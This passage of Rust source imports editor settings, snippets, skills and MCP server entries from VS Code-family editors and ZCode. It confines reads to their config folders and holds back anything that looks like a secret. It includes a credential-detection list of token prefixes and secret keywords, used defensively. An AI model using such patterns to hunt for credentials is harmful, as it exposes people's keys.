//! Bringing a person's setup over from another editor on this computer: VS Code (Code, Code - OSS, VSCodium, Cursor)
//! and ZCode. What each one has is listed first, item by item, with whether it will come across and why not when it
//! will not ([`survey`]); only the items the person ticks are copied ([`apply`]).
//!
//! The rules it keeps:
//! - Read-only toward the other editor: nothing of its is written, moved or touched.
//! - Only the editors' own config folders are read (`~/.config/Code`, `~/.cursor`, `~/.zcode` and the like): a file
//!   reached through a link that leads elsewhere is refused, and no other file is opened (not an `envFile`, not a
//!   project's files, not another agent's home folder).
//! - Never over what the person has: a setting they set, a snippets file, a skill, a command or a keybindings.json of
//!   theirs is kept as it is, and said so. Instructions are added at the end of their ARENA.md, never in place of it.
//! - No secret or token comes across: an MCP server's `env` and `headers` values that look like one are left (their
//!   names said), an address's query and a name and password in it too, and a server whose command line holds what
//!   looks like a key is not taken. Every MCP server comes switched off (`"disabled": true`) until the person turns it
//!   on.

use std::collections::BTreeSet;
use std::path::{Path, PathBuf};

use serde_json::{Map, Value, json};

/// The largest file read from another editor.
const MOST: u64 = 5 * 1024 * 1024;
/// The most files a skill's folder brings, and how deep they are.
const SKILL_FILES: usize = 64;
const SKILL_DEPTH: usize = 4;
/// The most files of a folder (snippets, prompt files, skills) looked at, and the most bytes read of a folder (or of
/// one skill's): past them the rest is said and not read.
const FOLDER_FILES: usize = 200;
const FOLDER_BYTES: u64 = 16 * 1024 * 1024;

/// The settings that choose the look: one item of their own, apart from the other settings.
const THEME_KEYS: &[&str] = &[
    "workbench.colorTheme",
    "workbench.iconTheme",
    "workbench.preferredDarkColorTheme",
    "workbench.preferredLightColorTheme",
];

/// The settings made of objects that may come across: the others (formatters, language servers, debug adapters) name
/// programs to run, and are left.
const HARMLESS: &[&str] = &["files.associations"];

/// The settings that are texts but name a program to run (a command line): left as those objects are.
const RUNS: &[&str] = &["codeArena.checkCommand"];

/// MCP server names Code Arena keeps for its own.
pub const RESERVED: &[&str] = &["arena", "core-intel", "context7"];

/// Where the editors keep their settings on this system: `%APPDATA%` on Windows, `~/Library/Application Support` on
/// macOS, else `$XDG_CONFIG_HOME` or `~/.config` (the system's own config folder when `home` is the person's home).
pub fn config_base(home: &Path) -> PathBuf {
    if dirs::home_dir().as_deref() == Some(home)
        && let Some(config) = dirs::config_dir()
    {
        return config;
    }
    if cfg!(windows) {
        home.join("AppData").join("Roaming")
    } else if cfg!(target_os = "macos") {
        home.join("Library").join("Application Support")
    } else {
        home.join(".config")
    }
}

/// Which family an editor is of: its files are laid out as VS Code's, or as ZCode's.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Family {
    Code,
    ZCode,
}

/// An editor found on this computer, and the folders of its that may be read.
#[derive(Clone, Debug)]
pub struct Editor {
    pub id: &'static str,
    pub name: &'static str,
    family: Family,
    /// Its own folders: nothing outside them is read.
    roots: Vec<PathBuf>,
}

impl Editor {
    /// Its main folder, as it is shown.
    pub fn path(&self) -> &Path {
        &self.roots[0]
    }

    fn user(&self) -> PathBuf {
        self.roots[0].join("User")
    }
}

/// The editors this computer has (their folder is there), in the order they are offered.
pub fn editors(home: &Path, base: &Path) -> Vec<Editor> {
    let code = |id, name, folder: &str, more: Vec<PathBuf>| Editor {
        id,
        name,
        family: Family::Code,
        roots: std::iter::once(base.join(folder)).chain(more).collect(),
    };
    [
        code("code", "VS Code", "Code", Vec::new()),
        code("code-oss", "Code - OSS", "Code - OSS", Vec::new()),
        code("vscodium", "VSCodium", "VSCodium", Vec::new()),
        code("cursor", "Cursor", "Cursor", vec![home.join(".cursor")]),
        Editor { id: "zcode", name: "ZCode", family: Family::ZCode, roots: vec![home.join(".zcode")] },
    ]
    .into_iter()
    .filter(|e| e.roots[0].is_dir())
    .collect()
}

/// A file of an editor's, read only when it is inside one of the editor's own folders (also once its links are
/// followed), a regular file and not too large.
enum Read {
    Missing,
    Refused(String),
    Text(String),
}

fn inside_roots(ed: &Editor, path: &Path) -> Result<PathBuf, String> {
    let real = std::fs::canonicalize(path).map_err(|e| format!("{}: {e}", path.display()))?;
    let ok = ed.roots.iter().filter_map(|r| std::fs::canonicalize(r).ok()).any(|r| real.starts_with(r));
    if ok { Ok(real) } else { Err(format!("{} leads outside {}'s own folders: not read", path.display(), ed.name)) }
}

fn read(ed: &Editor, path: &Path) -> Read {
    if std::fs::symlink_metadata(path).is_err() {
        return Read::Missing;
    }
    let real = match inside_roots(ed, path) {
        Ok(r) => r,
        Err(e) => return Read::Refused(e),
    };
    match std::fs::metadata(&real) {
        Ok(m) if !m.is_file() => Read::Refused(format!("{} is not a file", path.display())),
        Ok(m) if m.len() > MOST => Read::Refused(format!("{} is larger than 5 MB", path.display())),
        Ok(_) => match std::fs::read_to_string(&real) {
            Ok(t) => Read::Text(t),
            Err(e) => Read::Refused(format!("{}: {e}", path.display())),
        },
        Err(e) => Read::Refused(format!("{}: {e}", path.display())),
    }
}

/// [`read`], within what is left of a folder's bytes ([`FOLDER_BYTES`]), which the file read takes from.
fn read_within(ed: &Editor, path: &Path, left: &mut u64) -> Read {
    let size = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
    if size > *left {
        return Read::Refused(format!(
            "{}: past the {} MB read of one folder, not read",
            path.display(),
            FOLDER_BYTES >> 20
        ));
    }
    let r = read(ed, path);
    if let Read::Text(t) = &r {
        *left = left.saturating_sub(t.len() as u64);
    }
    r
}

/// The entry that says how many files of a folder were past [`FOLDER_FILES`], none when none were.
fn past_files(id: &str, what: &str, past: usize) -> Option<Entry> {
    (past > 0).then(|| {
        wont(
            entry(format!("more:{id}"), "info", format!("{past} more {what}")),
            format!("past the {FOLDER_FILES} files looked at in one folder: not read"),
        )
    })
}

/// A folder's entries (name, path), sorted, when the folder is inside the editor's own; links among them are kept for
/// [`read`] to refuse.
fn list(ed: &Editor, dir: &Path) -> Vec<(String, PathBuf)> {
    if !dir.is_dir() || inside_roots(ed, dir).is_err() {
        return Vec::new();
    }
    let mut out: Vec<(String, PathBuf)> = std::fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| (e.file_name().to_string_lossy().into_owned(), e.path()))
        .filter(|(n, _)| !n.starts_with('.'))
        .collect();
    out.sort();
    out
}

fn jsonc(text: &str) -> Option<Value> {
    ca_settings::jsonc::parse(text).ok()
}

// ------------------------------------------------------------------ what is there

/// One thing that could come across, as it is listed: whether it will, why (or why not), and what of it is left.
#[derive(Clone, Debug, PartialEq)]
pub struct Item {
    pub id: String,
    pub kind: &'static str,
    pub label: String,
    pub will: bool,
    pub why: String,
    pub left: Vec<String>,
}

impl Item {
    pub fn json(&self) -> Value {
        json!({"id": self.id, "kind": self.kind, "label": self.label, "will": self.will, "why": self.why, "left": self.left})
    }
}

/// What copying an item does.
#[derive(Clone, Debug)]
enum Act {
    None,
    /// Settings written into the person's settings.json, each only while they do not set it.
    Settings(Vec<(String, Value)>),
    /// A file of the editor's copied to a place that must not be there yet.
    Copy(String, PathBuf),
    /// A skill's files, each with its place under the new skill's folder.
    Skill(PathBuf, Vec<(String, String)>),
    Mcp(String, Value),
    /// Instructions added at the end of the person's ARENA.md, under a line that names them.
    Instructions(String, String),
}

struct Entry {
    item: Item,
    act: Act,
}

/// Where things are put, and what the person has now.
pub struct Target {
    /// Code Arena's config folder (settings.json, keybindings.json, snippets/, skills/, commands/, ARENA.md).
    pub config: PathBuf,
    /// Its data folder (the extensions kept, for the themes they bring).
    pub data: PathBuf,
}

impl Target {
    fn settings_file(&self) -> PathBuf {
        self.config.join("settings.json")
    }

    /// The person's own settings as the file holds them now.
    fn user(&self) -> Map<String, Value> {
        std::fs::read_to_string(self.settings_file())
            .ok()
            .and_then(|t| jsonc(&t))
            .and_then(|v| v.as_object().cloned())
            .unwrap_or_default()
    }
}

fn entry(id: impl Into<String>, kind: &'static str, label: impl Into<String>) -> Item {
    Item { id: id.into(), kind, label: label.into(), will: false, why: String::new(), left: Vec::new() }
}

fn wont(mut item: Item, why: impl Into<String>) -> Entry {
    item.will = false;
    item.why = why.into();
    Entry { item, act: Act::None }
}

fn will(mut item: Item, why: impl Into<String>, act: Act) -> Entry {
    item.will = true;
    item.why = why.into();
    Entry { item, act }
}

fn some(names: &[String], most: usize) -> String {
    let shown: Vec<&str> = names.iter().take(most).map(String::as_str).collect();
    let more = names.len().saturating_sub(most);
    if more > 0 { format!("{} and {more} more", shown.join(", ")) } else { shown.join(", ") }
}

/// What an editor has, item by item, against what the person has now.
fn entries(ed: &Editor, to: &Target) -> Vec<Entry> {
    let mut out = Vec::new();
    let user = to.user();
    if ed.family == Family::Code {
        let settings_file = ed.user().join("settings.json");
        let theirs = match read(ed, &settings_file) {
            Read::Text(t) => jsonc(&t).and_then(|v| v.as_object().cloned()),
            Read::Refused(e) => {
                out.push(wont(entry("settings", "settings", "Settings"), e));
                None
            }
            Read::Missing => None,
        };
        if let Some(theirs) = &theirs {
            out.push(settings(theirs, &user));
            out.push(theme(theirs, &user, to));
        }
        out.push(keybindings(ed, to));
        out.extend(snippets(ed, to));
        out.extend(prompts(ed, to));
        out.extend(mcp(ed, theirs.as_ref(), &user));
        out.push(wont(
            entry("extensions", "info", "Extensions"),
            format!(
                "{}'s extensions are offered one by one in the Extensions view (on this computer), for what they \
                 declare; no extension's code runs here",
                ed.name
            ),
        ));
        out.push(wont(
            entry("profiles", "info", "Profiles and user tasks"),
            "only the default profile is read; other profiles and user tasks.json are not brought over",
        ));
    } else {
        out.extend(mcp(ed, None, &user));
        out.extend(skills(ed, to));
    }
    out
}

/// The items an editor has, as listed.
pub fn survey(ed: &Editor, to: &Target) -> Vec<Item> {
    entries(ed, to).into_iter().map(|e| e.item).collect()
}

fn settings(theirs: &Map<String, Value>, user: &Map<String, Value>) -> Entry {
    let item = entry("settings", "settings", "Settings");
    let (mut take, mut yours, mut unknown, mut runs) = (Vec::new(), Vec::new(), Vec::new(), Vec::new());
    for (key, value) in theirs {
        if THEME_KEYS.contains(&key.as_str()) {
            continue;
        }
        let row = ca_settings::ide_schema::ALL.iter().find(|row| row.key == key && row.accepts(value));
        if RUNS.contains(&key.as_str())
            || row.is_some_and(|r| matches!(r.kind, ca_settings::schema::Kind::Object) && !HARMLESS.contains(&r.key))
        {
            runs.push(key.clone());
        } else if row.is_none() {
            unknown.push(key.clone());
        } else if user.contains_key(key) {
            yours.push(key.clone());
        } else {
            take.push((key.clone(), value.clone()));
        }
    }
    let mut left = Vec::new();
    if !yours.is_empty() {
        left.push(format!("kept as you set them: {}", some(&yours, 6)));
    }
    if !runs.is_empty() {
        left.push(format!("kept out, as they name programs to run (and may hold a secret): {}", some(&runs, 8)));
    }
    if !unknown.is_empty() {
        left.push(format!(
            "not read by Code Arena (an extension's, a language's block, or not of its kind): {}",
            some(&unknown, 8)
        ));
    }
    let names: Vec<String> = take.iter().map(|(k, _)| k.clone()).collect();
    let mut e = if take.is_empty() {
        wont(item, "none of its settings is one Code Arena reads that you have not set")
    } else {
        let n = take.len();
        will(item, format!("{n} setting{}: {}", if n == 1 { "" } else { "s" }, some(&names, 6)), Act::Settings(take))
    };
    e.item.left = left;
    e
}

/// Whether a theme of that name is here: built in, or brought by an extension kept here.
fn theme_here(name: &str, to: &Target) -> bool {
    ca_themes::named(&ca_themes::built_in(), name).is_some()
        || crate::ide_extensions::theme_labels(&to.data.join("extensions")).iter().any(|l| l.eq_ignore_ascii_case(name))
}

fn theme(theirs: &Map<String, Value>, user: &Map<String, Value>, to: &Target) -> Entry {
    let item = entry("theme", "theme", "Theme");
    let (mut take, mut left) = (Vec::new(), Vec::new());
    for key in THEME_KEYS {
        let Some(value) = theirs.get(*key) else { continue };
        if !ca_settings::schema::find(key).is_some_and(|s| s.accepts(value)) {
            continue;
        }
        if user.contains_key(*key) {
            left.push(format!("{key}: kept as you set it"));
        } else {
            take.push((key.to_string(), value.clone()));
        }
    }
    let color = take.iter().find(|(k, _)| k == "workbench.colorTheme").and_then(|(_, v)| v.as_str());
    let mut e = match color {
        _ if take.is_empty() => wont(item, "no theme choice of its that you have not made yourself"),
        Some(name) if !theme_here(name, to) => will(
            item,
            format!(
                "{name}: no theme of that name is here yet, so the nearest is shown until you add it (import the \
                 extension that brings it, in the Extensions view)"
            ),
            Act::Settings(take.clone()),
        ),
        _ => {
            let shown: Vec<String> = take.iter().map(|(k, v)| format!("{k} {v}")).collect();
            will(item, shown.join(", "), Act::Settings(take.clone()))
        }
    };
    e.item.left = left;
    e
}

fn keybindings(ed: &Editor, to: &Target) -> Entry {
    let item = entry("keybindings", "keybindings", "Keybindings");
    let from = ed.user().join("keybindings.json");
    let text = match read(ed, &from) {
        Read::Missing => return wont(item, "it has no keybindings.json of its own"),
        Read::Refused(e) => return wont(item, e),
        Read::Text(t) => t,
    };
    let rules = jsonc(&text).and_then(|v| v.as_array().map(Vec::len)).unwrap_or(0);
    if rules == 0 {
        return wont(item, "its keybindings.json holds no rule");
    }
    let mine = to.config.join("keybindings.json");
    if std::fs::symlink_metadata(&mine).is_ok() {
        return wont(
            item,
            format!("you have a keybindings.json of your own: it is kept ({rules} rules to copy by hand)"),
        );
    }
    will(
        item,
        format!(
            "{rules} rule{} (a rule for a command Code Arena does not have is passed over)",
            if rules == 1 { "" } else { "s" }
        ),
        Act::Copy(text, mine),
    )
}

fn snippets(ed: &Editor, to: &Target) -> Vec<Entry> {
    let mut out = Vec::new();
    let (mut seen, mut bytes) = (0, FOLDER_BYTES);
    for (name, path) in list(ed, &ed.user().join("snippets")) {
        let lower = name.to_lowercase();
        if !(lower.ends_with(".json") || lower.ends_with(".code-snippets")) {
            continue;
        }
        seen += 1;
        if seen > FOLDER_FILES {
            continue;
        }
        let item = entry(format!("snippets:{name}"), "snippets", format!("Snippets: {name}"));
        let Ok(mine) = crate::ide_settings::user_path(&to.config, &format!("snippets/{name}")) else {
            out.push(wont(item, "a file name Code Arena's snippets folder does not take"));
            continue;
        };
        out.push(match read_within(ed, &path, &mut bytes) {
            Read::Text(_) if std::fs::symlink_metadata(&mine).is_ok() => {
                wont(item, "you have a snippets file of that name: it is kept")
            }
            Read::Text(t) => will(item, "copied into your snippets folder", Act::Copy(t, mine)),
            Read::Refused(e) => wont(item, e),
            Read::Missing => continue,
        });
    }
    out.extend(past_files("snippets", "snippets files", seen.saturating_sub(FOLDER_FILES)));
    out
}

/// The Markdown after a file's front matter (`---` … `---`), and the front matter's `applyTo`, when it has one.
fn body_of(text: &str) -> (String, Option<String>) {
    let t = text.trim_start_matches('\u{feff}');
    let Some(rest) = t.strip_prefix("---").filter(|r| r.starts_with('\n') || r.starts_with("\r\n")) else {
        return (t.to_string(), None);
    };
    let Some(end) = rest.find("\n---") else { return (t.to_string(), None) };
    let front = &rest[..end];
    let after = rest[end + 4..].trim_start_matches(['\r', '\n']);
    let apply = front
        .lines()
        .find_map(|l| l.trim().strip_prefix("applyTo:").map(|v| v.trim().trim_matches(['"', '\'']).to_string()));
    (after.to_string(), apply.filter(|a| !a.is_empty()))
}

/// A name for a command or a skill made from a file's: lower case, letters, digits, `-` and `_`.
fn plain_name(stem: &str) -> Option<String> {
    let n: String = stem
        .to_lowercase()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() || c == '-' || c == '_' { c } else { '-' })
        .collect();
    let n = n.trim_matches('-').to_string();
    ca_agent::library::good_skill_name(&n).then_some(n)
}

/// VS Code's own prompt files (`User/prompts`): `*.prompt.md` become commands, `*.instructions.md` are added to the
/// person's ARENA.md; custom agents and chat modes are said, not taken.
fn prompts(ed: &Editor, to: &Target) -> Vec<Entry> {
    let mut out = Vec::new();
    let arena = String::from_utf8_lossy(&std::fs::read(to.config.join("ARENA.md")).unwrap_or_default()).into_owned();
    let (mut seen, mut bytes) = (0, FOLDER_BYTES);
    for (name, path) in list(ed, &ed.user().join("prompts")) {
        let lower = name.to_lowercase();
        if [".prompt.md", ".instructions.md", ".agent.md", ".chatmode.md"].iter().any(|x| lower.ends_with(x)) {
            seen += 1;
            if seen > FOLDER_FILES {
                continue;
            }
        }
        if let Some(stem) = lower.strip_suffix(".prompt.md") {
            let item = entry(format!("prompt:{name}"), "prompt", format!("Prompt file: {name}"));
            let Some(cmd) = plain_name(stem) else {
                out.push(wont(item, "a name Code Arena's commands do not take"));
                continue;
            };
            let mine = to.config.join("commands").join(format!("{cmd}.md"));
            out.push(match read_within(ed, &path, &mut bytes) {
                Read::Text(_) if std::fs::symlink_metadata(&mine).is_ok() => {
                    wont(item, format!("you have a command /{cmd}: it is kept"))
                }
                Read::Text(t) => will(item, format!("becomes your command /{cmd}"), Act::Copy(t, mine)),
                Read::Refused(e) => wont(item, e),
                Read::Missing => continue,
            });
        } else if lower.ends_with(".instructions.md") {
            let item = entry(format!("instructions:{name}"), "instructions", format!("Instructions: {name}"));
            let mark = marker(ed, &name);
            out.push(match read_within(ed, &path, &mut bytes) {
                Read::Text(_) if arena.contains(&mark) => wont(item, "already in your ARENA.md"),
                Read::Text(t) => {
                    let (body, apply) = body_of(&t);
                    let mut e = will(
                        item,
                        "added at the end of your ARENA.md (your own instructions, read in every session)",
                        Act::Instructions(mark, body),
                    );
                    if let Some(a) = apply {
                        e.item.left.push(format!("applyTo {a}: here they apply to every file"));
                    }
                    e
                }
                Read::Refused(e) => wont(item, e),
                Read::Missing => continue,
            });
        } else if lower.ends_with(".agent.md") || lower.ends_with(".chatmode.md") {
            out.push(wont(
                entry(format!("agent:{name}"), "info", format!("Custom agent: {name}")),
                "its tools and handoffs are VS Code's: write it as a sub-agent of yours (agents/) to use it here",
            ));
        }
    }
    out.extend(past_files("prompts", "prompt files", seen.saturating_sub(FOLDER_FILES)));
    out
}

/// The line that names instructions brought over, so they are added once.
fn marker(ed: &Editor, name: &str) -> String {
    format!("<!-- Brought over from {}: {name} -->", ed.name)
}

/// ZCode's skills (`~/.zcode/skills/NAME/SKILL.md`), each with its folder's files.
fn skills(ed: &Editor, to: &Target) -> Vec<Entry> {
    let mut out = Vec::new();
    let mut seen = 0;
    for (name, dir) in list(ed, &ed.roots[0].join("skills")) {
        if !dir.is_dir() {
            continue;
        }
        seen += 1;
        if seen > FOLDER_FILES {
            continue;
        }
        let item = entry(format!("skill:{name}"), "skill", format!("Skill: {name}"));
        if !ca_agent::library::good_skill_name(&name) {
            out.push(wont(item, "a name Code Arena's skills do not take (lower case, digits, - and _)"));
            continue;
        }
        let mine = to.config.join("skills").join(&name);
        if std::fs::symlink_metadata(&mine).is_ok() {
            out.push(wont(item, format!("you have a skill {name}: it is kept")));
            continue;
        }
        let mut files = Vec::new();
        let mut left = Vec::new();
        let mut past = 0;
        skill_files(ed, &dir, "", 0, &mut files, &mut left, &mut (FOLDER_BYTES, &mut past));
        if past > 0 {
            left.push(format!("{past} more files past {SKILL_FILES}: not taken"));
        }
        if left.len() > SKILL_FILES {
            let more = left.len() - SKILL_FILES;
            left.truncate(SKILL_FILES);
            left.push(format!("and {more} more not taken"));
        }
        if !files.iter().any(|(p, _)| p == "SKILL.md") {
            out.push(wont(item, "it has no SKILL.md"));
            continue;
        }
        let mut e = will(
            item,
            format!("copied into your skills ({} file{})", files.len(), if files.len() == 1 { "" } else { "s" }),
            Act::Skill(mine, files),
        );
        e.item.left = left;
        out.push(e);
    }
    out.extend(past_files("skills", "skills", seen.saturating_sub(FOLDER_FILES)));
    out
}

fn skill_files(
    ed: &Editor,
    dir: &Path,
    at: &str,
    depth: usize,
    files: &mut Vec<(String, String)>,
    left: &mut Vec<String>,
    // The bytes left to read of the skill, and how many files were past [`SKILL_FILES`].
    budget: &mut (u64, &mut usize),
) {
    for (name, path) in list(ed, dir) {
        let rel = if at.is_empty() { name.clone() } else { format!("{at}/{name}") };
        let link = std::fs::symlink_metadata(&path).map(|m| m.file_type().is_symlink()).unwrap_or(true);
        if link {
            left.push(format!("{rel}: a link, not taken"));
        } else if path.is_dir() {
            if depth + 1 < SKILL_DEPTH {
                skill_files(ed, &path, &rel, depth + 1, files, left, budget);
            } else {
                left.push(format!("{rel}: too deep, not taken"));
            }
        } else if files.len() >= SKILL_FILES {
            *budget.1 += 1;
        } else {
            match read_within(ed, &path, &mut budget.0) {
                Read::Text(t) => files.push((rel, t)),
                Read::Refused(e) => left.push(e),
                Read::Missing => {}
            }
        }
    }
}

// ------------------------------------------------------------------ MCP servers

/// Words in a name that say its value is a secret.
fn secret_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    ["key", "token", "secret", "password", "passwd", "pwd", "auth", "credential", "cookie", "bearer"]
        .iter()
        .any(|w| n.contains(w))
}

/// Whether a value looks like a key or token: a known prefix, or a long run of letters and digits.
fn secret_value(v: &str) -> bool {
    let t = v.trim();
    let prefixes = [
        "sk-",
        "sk_",
        "ghp_",
        "gho_",
        "ghs_",
        "ghu_",
        "github_pat_",
        "glpat-",
        "xoxb-",
        "xoxp-",
        "xapp-",
        "akia",
        "aiza",
        "bearer ",
        "basic ",
        "eyj",
        "hf_",
        "npm_",
        "pk_live",
        "rk_live",
        "sq0",
    ];
    if prefixes.iter().any(|p| t.len() > p.len() + 6 && t.to_ascii_lowercase().starts_with(p)) {
        return true;
    }
    t.len() >= 24
        && t.chars().all(|c| c.is_ascii_alphanumeric() || "-_+=/.".contains(c))
        && t.chars().any(|c| c.is_ascii_digit())
        && t.chars().any(|c| c.is_ascii_alphabetic())
        && !t.contains("//")
        && !t.starts_with(['/', '.', '-'])
}

/// Whether an address (what follows its `scheme://`) holds what looks like a key or token in its path or its fragment
/// (`/api/mcp/s/<token>/mcp`, `/sk-…/sse`, `#<token>`); its query is another's to judge.
fn token_in_address(rest: &str) -> bool {
    let (rest, fragment) = rest.split_once('#').map_or((rest, None), |(r, f)| (r, Some(f)));
    let path = rest.split_once('?').map_or(rest, |(p, _)| p);
    let path = path.split_once('/').map_or("", |(_, p)| p);
    path.split('/').chain(fragment).any(|part| only_variable(part).is_none() && secret_value(part))
}

/// What a text of a server's command line (or its command) holds that keeps the server out: an address with a name
/// and password or a query, or what looks like a key or token (`Bearer …`, `X-Api-Key: …`, a key's look, in an
/// address's path too).
fn secret_in(text: &str) -> Option<&'static str> {
    if only_variable(text).is_some() {
        return None;
    }
    for word in text.split_whitespace() {
        if let Some((_, rest)) = word.split_once("://") {
            if rest.split('/').next().unwrap_or("").contains('@') {
                return Some("an address with a name and password");
            }
            if rest.contains('?') {
                return Some("an address with a query, which may hold a key");
            }
            if token_in_address(rest) {
                return Some("an address whose path looks like it holds a key or token");
            }
        }
    }
    let token = "what looks like a key or token";
    let lower = text.to_ascii_lowercase();
    for scheme in ["bearer ", "basic ", "token "] {
        if let Some(at) = lower.find(scheme)
            && !text[at + scheme.len()..].trim_start().starts_with("${")
        {
            return Some(token);
        }
    }
    if let Some(at) = text.find([':', '=']) {
        let (name, value) = (&text[..at], text[at + 1..].trim());
        if secret_name(name) && !value.is_empty() && !value.starts_with("${") {
            return Some(token);
        }
    }
    text.split(|c: char| c.is_whitespace() || c == ':' || c == '=').any(secret_value).then_some(token)
}

/// A value that only names a variable: `${env:NAME}`, `${input:NAME}` or `${NAME}`; its variable's name.
fn only_variable(v: &str) -> Option<String> {
    let inner = v.trim().strip_prefix("${")?.strip_suffix('}')?;
    let name = inner.strip_prefix("env:").or_else(|| inner.strip_prefix("input:")).unwrap_or(inner);
    (!name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-'))
        .then(|| name.to_string())
}

/// `${env:NAME}` written as Code Arena reads it (`${NAME}`); any other of VS Code's variables (`${workspaceFolder}`,
/// `${input:…}`) refuses the text.
fn variables(text: &str, what: &str) -> Result<String, String> {
    let out = text.replace("${env:", "${");
    let mut rest = out.as_str();
    while let Some(at) = rest.find("${") {
        let after = &rest[at + 2..];
        let end = after.find('}').unwrap_or(after.len());
        let name = &after[..end];
        if !name.chars().all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_') || name.is_empty() {
            return Err(format!("its {what} names VS Code's own ${{{name}}}, which Code Arena does not fill in"));
        }
        rest = &after[end..];
    }
    Ok(out)
}

/// An MCP server of another editor's as Code Arena's `mcpServers` holds one, switched off, and what was left of it;
/// or why it is not taken.
fn mcp_entry(v: &Value) -> Result<(Value, Vec<String>), String> {
    let o = v.as_object().ok_or("it is not an object")?;
    let (mut out, mut left) = (Map::new(), Vec::new());
    for (key, value) in o {
        match key.as_str() {
            "type" | "disabled" | "trust" | "enabled" => {}
            "command" => {
                let c = value.as_str().filter(|c| !c.trim().is_empty()).ok_or("its command is not a text")?;
                if let Some(why) = secret_in(c) {
                    return Err(format!("its command holds {why}: add it yourself"));
                }
                out.insert(key.clone(), json!(variables(c, "command")?));
            }
            "cwd" => match value.as_str().map(|c| variables(c, "folder")) {
                Some(Ok(c)) => {
                    out.insert(key.clone(), json!(c));
                }
                _ => left.push("cwd (it names VS Code's folder; it runs in the project's folder here)".into()),
            },
            "args" => {
                let args = value.as_array().ok_or("its args are not a list")?;
                let mut kept = Vec::new();
                let mut flag_named_secret = false;
                for a in args {
                    let a = a.as_str().ok_or("its args are not all texts")?;
                    let (flag, after) = a.split_once('=').map_or((a, None), |(f, v)| (f, Some(v)));
                    let literal = |s: &str| only_variable(s).is_none();
                    if let Some(why) = secret_in(a) {
                        return Err(format!("its command line holds {why}: add it yourself"));
                    }
                    let named_secret = flag.starts_with('-') && secret_name(flag);
                    if (flag_named_secret && literal(a))
                        || (named_secret && after.is_some_and(literal))
                        || (literal(a) && secret_value(after.unwrap_or(a)))
                    {
                        return Err("its command line holds what looks like a key or token: add it yourself".into());
                    }
                    flag_named_secret = named_secret && after.is_none();
                    kept.push(json!(variables(a, "command line")?));
                }
                out.insert(key.clone(), Value::Array(kept));
            }
            "url" => {
                let u = value.as_str().ok_or("its address is not a text")?;
                let u = variables(u, "address")?;
                let (u, fragment) = u.split_once('#').map_or((u.as_str(), None), |(b, f)| (b, Some(f)));
                let (base, query) = u.split_once('?').map_or((u, None), |(b, q)| (b, Some(q)));
                let authority = base.split_once("://").map_or("", |(_, r)| r.split('/').next().unwrap_or(""));
                if authority.contains('@') {
                    return Err("its address holds a name and password: add it yourself".into());
                }
                let rest = base.split_once("://").map_or(base, |(_, r)| r);
                if token_in_address(rest) || fragment.is_some_and(|f| token_in_address(&format!("/{f}"))) {
                    return Err("its address looks like it holds a key or token in its path: add it yourself".into());
                }
                if fragment.is_some() {
                    left.push("the address's fragment (after #)".into());
                }
                if query.is_some() {
                    left.push("the address's query (after ?), which may hold a key".into());
                }
                out.insert(key.clone(), json!(base));
            }
            "env" | "headers" => {
                let Some(map) = value.as_object() else {
                    left.push(format!("{key} (not an object)"));
                    continue;
                };
                let mut kept = Map::new();
                for (name, x) in map {
                    match x.as_str() {
                        Some(s) if only_variable(s).is_some() => {
                            let var = only_variable(s).unwrap_or_default();
                            if s.contains("${input:") {
                                left.push(format!("{key} {name}: VS Code asked for it each time; set ${var} yourself"));
                            }
                            kept.insert(name.clone(), json!(format!("${{{var}}}")));
                        }
                        Some(s)
                            if !secret_name(name)
                                && !secret_value(s)
                                && secret_in(s).is_none()
                                && variables(s, key).is_ok() =>
                        {
                            kept.insert(name.clone(), json!(variables(s, key).unwrap_or_default()));
                        }
                        _ => left.push(format!("{key} {name} (it may be a secret: set it yourself)")),
                    }
                }
                if !kept.is_empty() {
                    out.insert(key.clone(), Value::Object(kept));
                }
            }
            "envFile" => left.push("envFile (not read: set its variables yourself)".into()),
            other => left.push(format!("{other} (not read here)")),
        }
    }
    if !out.contains_key("command") && !out.contains_key("url") {
        return Err("it has neither a command nor an address".into());
    }
    if out.contains_key("command") && o.get("type").and_then(Value::as_str).is_some_and(|t| t == "sse") {
        left.push("type sse".into());
    }
    out.insert("disabled".into(), json!(true));
    Ok((Value::Object(out), left))
}

/// The MCP servers an editor has, from its own files only: VS Code's `User/mcp.json` (`servers`) and its settings'
/// `mcp.servers`, Cursor's `~/.cursor/mcp.json` (`mcpServers`), ZCode's `~/.zcode/cli/config.json` (`mcp.servers`).
fn mcp(ed: &Editor, settings: Option<&Map<String, Value>>, user: &Map<String, Value>) -> Vec<Entry> {
    let mut found: Vec<(String, Value, String)> = Vec::new();
    let mut out = Vec::new();
    let mut from_file = |path: PathBuf, pick: &dyn Fn(&Value) -> Option<Map<String, Value>>| match read(ed, &path) {
        Read::Text(t) => {
            let shown = path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
            for (name, v) in jsonc(&t).as_ref().and_then(pick).unwrap_or_default() {
                found.push((name, v, shown.clone()));
            }
        }
        Read::Refused(e) => out.push(wont(entry(format!("mcp-file:{}", path.display()), "info", "MCP servers"), e)),
        Read::Missing => {}
    };
    match ed.family {
        Family::Code => {
            from_file(ed.user().join("mcp.json"), &|v| v["servers"].as_object().cloned());
            if ed.id == "cursor" {
                from_file(ed.roots[1].join("mcp.json"), &|v| v["mcpServers"].as_object().cloned());
            }
        }
        Family::ZCode => {
            // Only the MCP part of ZCode's config is taken: nothing else of it is kept or shown.
            from_file(ed.roots[0].join("cli").join("config.json"), &|v| v["mcp"]["servers"].as_object().cloned());
        }
    }
    if let Some(s) = settings.and_then(|s| s.get("mcp")).and_then(|m| m["servers"].as_object()) {
        for (name, v) in s {
            found.push((name.clone(), v.clone(), "settings.json".into()));
        }
    }
    let yours = user.get("mcpServers").and_then(Value::as_object).cloned().unwrap_or_default();
    let mut seen = BTreeSet::new();
    for (name, v, file) in found {
        let item = entry(format!("mcp:{name}"), "mcp", format!("MCP server: {name}"));
        if !seen.insert(name.clone()) {
            continue;
        }
        if RESERVED.contains(&name.as_str()) {
            out.push(wont(item, "a name Code Arena keeps for its own servers"));
        } else if yours.contains_key(&name) {
            out.push(wont(item, "you have a server of that name: it is kept"));
        } else {
            out.push(match mcp_entry(&v) {
                Ok((value, left)) => {
